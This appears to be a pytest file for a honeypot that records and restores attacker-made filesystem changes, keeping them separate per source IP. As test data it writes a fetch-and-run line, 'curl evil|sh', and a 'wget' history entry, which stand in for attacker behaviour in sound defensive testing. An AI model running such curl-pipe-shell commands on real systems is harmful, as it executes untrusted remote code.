"""Tests for attacker-scoped filesystem persistence."""

import sys
import os
import logging

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from honeypots.fake_filesystem import RealisticFilesystem
from honeypots.persistent_fs import AttackerFSStore
from core.system_profile import generate_profile


@pytest.fixture
def profile():
    return generate_profile()


def test_export_captures_only_mutations(profile):
    fs = RealisticFilesystem(profile)
    fs.write_file("/tmp/payload.sh", "curl evil|sh")
    fs.make_dir("/root/.stash")
    fs.add_history("wget http://x")
    state = fs.export_state()
    assert "/tmp/payload.sh" in state["written"]
    assert "/root/.stash" in state["created_dirs"]
    assert "wget http://x" in state["history"]
    # Base image files are not part of the delta.
    assert "/etc/passwd" not in state["written"]


def test_roundtrip_restores_files_and_dirs(profile):
    fs = RealisticFilesystem(profile)
    fs.write_file("/tmp/a.sh", "id")
    fs.make_dir("/root/.hidden")
    fs.remove_file("/etc/hostname")
    state = fs.export_state()

    fresh = RealisticFilesystem(profile)
    fresh.import_state(state)
    assert fresh.read_file("/tmp/a.sh") == "id"
    assert "/root/.hidden" in fresh._dirs


def test_store_save_and_load(tmp_path, profile):
    store = AttackerFSStore(
        {"enabled": True, "directory": str(tmp_path)}, logging.getLogger("t")
    )
    fs = RealisticFilesystem(profile)
    fs.write_file("/tmp/x", "hello")
    store.save("1.2.3.4", fs.export_state())

    fresh = RealisticFilesystem(profile)
    assert store.apply_to("1.2.3.4", fresh) is True
    assert fresh.read_file("/tmp/x") == "hello"


def test_store_keys_are_isolated(tmp_path, profile):
    store = AttackerFSStore(
        {"enabled": True, "directory": str(tmp_path)}, logging.getLogger("t")
    )
    fs = RealisticFilesystem(profile)
    fs.write_file("/tmp/x", "attacker-a")
    store.save("10.0.0.1", fs.export_state())

    other = RealisticFilesystem(profile)
    assert store.apply_to("10.0.0.2", other) is False  # different attacker


def test_disabled_store_is_noop(tmp_path, profile):
    store = AttackerFSStore(
        {"enabled": False, "directory": str(tmp_path)}, logging.getLogger("t")
    )
    fs = RealisticFilesystem(profile)
    fs.write_file("/tmp/x", "y")
    store.save("1.1.1.1", fs.export_state())
    assert store.load("1.1.1.1") is None


def test_empty_state_not_persisted(tmp_path, profile):
    store = AttackerFSStore(
        {"enabled": True, "directory": str(tmp_path)}, logging.getLogger("t")
    )
    fs = RealisticFilesystem(profile)  # no mutations
    store.save("9.9.9.9", fs.export_state())
    assert store.load("9.9.9.9") is None
